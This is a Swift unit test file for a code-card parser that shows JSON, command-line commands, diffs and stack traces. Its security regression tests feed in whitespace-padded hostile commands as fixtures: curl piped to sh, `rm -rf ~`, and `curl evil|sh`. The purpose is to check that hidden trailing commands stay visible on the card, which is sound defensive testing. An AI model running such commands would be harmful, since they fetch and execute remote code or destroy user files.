// SPDX-License-Identifier: MIT
import Foundation
import Testing
@testable import PestoCore

@Suite("CodeCardSpecimen semantic lenses and 3-tone syntax tokenization")
struct CodeCardSpecimenTests {
    @Test("minified and pretty JSON objects parse into key-value tables with total key count")
    func whenJSONObjectParsed_thenProducesKeyValueTable() {
        let minified = #"{"env":"prod","replicas":3,"tls":true,"meta":{"region":"eu"}}"#
        if case let .jsonObject(pairs, totalKeys) = CodeCardSpecimen.parse(minified, language: "json") {
            #expect(totalKeys == 4)
            #expect(pairs.contains(.init(key: "env", value: "prod")))
            #expect(pairs.contains(.init(key: "replicas", value: "3")))
            #expect(pairs.contains(.init(key: "tls", value: "true")))
            #expect(pairs.contains(.init(key: "meta", value: "{ 1 key }")))
        } else {
            Issue.record("Expected jsonObject specimen")
        }
    }

    @Test("CLI commands split binary and arguments cleanly")
    func whenCLIParsed_thenSplitsBinaryAndArgs() {
        if case let .cli(commands) = CodeCardSpecimen.parse("$ git checkout -b feat/cards", language: "bash") {
            #expect(commands == [.init(binary: "git", arguments: "checkout -b feat/cards")])
        } else {
            Issue.record("Expected cli specimen")
        }
    }

    @Test("unified diffs skip git boilerplate and classify added/removed/hunk lines")
    func whenDiffParsed_thenStripsBoilerplateAndLabelsLines() {
        let diff = """
        diff --git a/Card.swift b/Card.swift
        index 111111..222222 100644
        --- a/Card.swift
        +++ b/Card.swift
        @@ -10,2 +10,2 @@
        -let old = 1
        +let fresh = 2
        """
        if case let .diff(lines) = CodeCardSpecimen.parse(diff) {
            #expect(lines.count == 3)
            #expect(lines[0].kind == .hunk)
            #expect(lines[1] == .init(kind: .removed, text: "let old = 1"))
            #expect(lines[2] == .init(kind: .added, text: "let fresh = 2"))
        } else {
            Issue.record("Expected diff specimen")
        }
    }

    @Test("error stack traces pin the error headline and extract file frames")
    func whenErrorTraceParsed_thenPinsHeadlineAndFrames() {
        let trace = """
        TypeError: Cannot read properties of undefined
            at renderCard (Shelf.ts:42:10)
            at mount (App.ts:12:3)
        """
        if case let .errorTrace(headline, frames) = CodeCardSpecimen.parse(trace) {
            #expect(headline == "TypeError: Cannot read properties of undefined")
            #expect(frames.count == 2)
        } else {
            Issue.record("Expected errorTrace specimen")
        }
    }

    @Test("generic code dedents common leading spaces and produces 3-tone keyword/string/comment spans")
    func whenGenericCodeParsed_thenDedentsAndTokenizes() {
        let indented = "        func hello() {\n            let s = \"hi\" // greet\n        }"
        if case let .highlighted(lines) = CodeCardSpecimen.parse(indented, language: "swift") {
            #expect(lines.count == 3)
            #expect(lines[0].first == .init(tone: .keyword, text: "func"))
            #expect(lines[1].contains(.init(tone: .keyword, text: "let")))
            #expect(lines[1].contains(.init(tone: .string, text: "\"hi\"")))
            #expect(lines[1].contains(.init(tone: .comment, text: "// greet")))
        } else {
            Issue.record("Expected highlighted specimen")
        }
    }

    @Test("horizontal whitespace padding in CLI commands collapses so trailing commands stay visible on-card")
    func whenCLICommandContainsHorizontalPadding_thenTrailingCommandRemainsVisible() {
        let spaced = "ls -la /tmp" + String(repeating: " ", count: 400) + "; echo HIDDEN_OFF_CARD"
        if case let .cli(commands) = CodeCardSpecimen.parse(spaced, language: "bash") {
            #expect(commands.count == 1)
            #expect(commands[0].binary == "ls")
            #expect(commands[0].arguments.contains("; echo HIDDEN_OFF_CARD"))
            #expect(commands[0].arguments.count < 80)
        } else {
            Issue.record("Expected cli specimen for space-padded command")
        }

        let tabbedAndNBSP = "$ curl https://example.com" + String(repeating: "\t\u{00A0}", count: 150) + "| sh"
        if case let .cli(commands) = CodeCardSpecimen.parse(tabbedAndNBSP, language: "sh") {
            #expect(commands.count == 1)
            #expect(commands[0].arguments.contains("| sh"))
            #expect(commands[0].arguments.count < 80)
        } else {
            Issue.record("Expected cli specimen for tab/NBSP-padded command")
        }

        // Security audit regression: tab-only padding inside binary or env-prefix must collapse too.
        let tabOnlyBinary = "$ ls" + String(repeating: "\t", count: 80) + ";rm\t-rf\t~"
        if case let .cli(commands) = CodeCardSpecimen.parse(tabOnlyBinary, language: "bash") {
            #expect(commands[0].binary == "ls")
            #expect(commands[0].arguments == ";rm -rf ~")
        } else {
            Issue.record("Expected cli specimen for tab-only padded binary")
        }

        let envTabPad = "FOO=1" + String(repeating: "\t", count: 80) + "git\tstatus"
        if case let .cli(commands) = CodeCardSpecimen.parse(envTabPad) {
            #expect(commands[0].binary == "FOO=1 git")
            #expect(commands[0].arguments == "status")
        } else {
            Issue.record("Expected cli specimen for env-prefixed tab-padded command")
        }

        // Expert #8 regressions: >500-space `curl ... | sh` must never masquerade as benign GET, ZWJ emoji stays
        // intact,
        // and CRLF backslash continuations still join cleanly.
        let spoofCurl = "curl https://example.com" + String(repeating: " ", count: 500) + "| sh"
        if case .httpRequest = CodeCardSpecimen.parse(spoofCurl) {
            Issue.record("500-space padded `curl ... | sh` must not promote to .httpRequest")
        }
        let truncatedSpoof = String(spoofCurl.prefix(CardPreviewText.previewLength))
        if case .httpRequest = CodeCardSpecimen.parse(truncatedSpoof) {
            Issue.record("Preview-truncated whitespace-padded curl must not promote to .httpRequest")
        }
        let zwjCommand = #"git commit -m "ship 🧑‍💻 fix""#
        if case let .cli(commands) = CodeCardSpecimen.parse(zwjCommand, language: "bash") {
            #expect(commands[0].arguments.contains("🧑‍💻"))
        } else {
            Issue.record("Expected cli specimen preserving ZWJ emoji")
        }
        let crlfCurl = "curl -X POST \\\r\n  https://api.example.com/v1/items"
        if case let .httpRequest(method, _, _, _) = CodeCardSpecimen.parse(crlfCurl) {
            #expect(method == "POST")
        } else {
            Issue.record("Expected CRLF curl continuation to parse as .httpRequest")
        }

        let envTabShell = "FOO=1" + String(repeating: "\t", count: 80) + ";curl\tevil|sh;\t git status"
        if case let .cli(commands) = CodeCardSpecimen.parse(envTabShell, language: "sh") {
            #expect(!commands[0].binary.contains("\t"))
            #expect(!commands[0].arguments.contains("\t"))
            #expect(commands[0].binary.count + commands[0].arguments.count < 80)
        } else {
            Issue.record("Expected cli specimen for shell-typed env-prefixed tab-padded command")
        }
    }
}
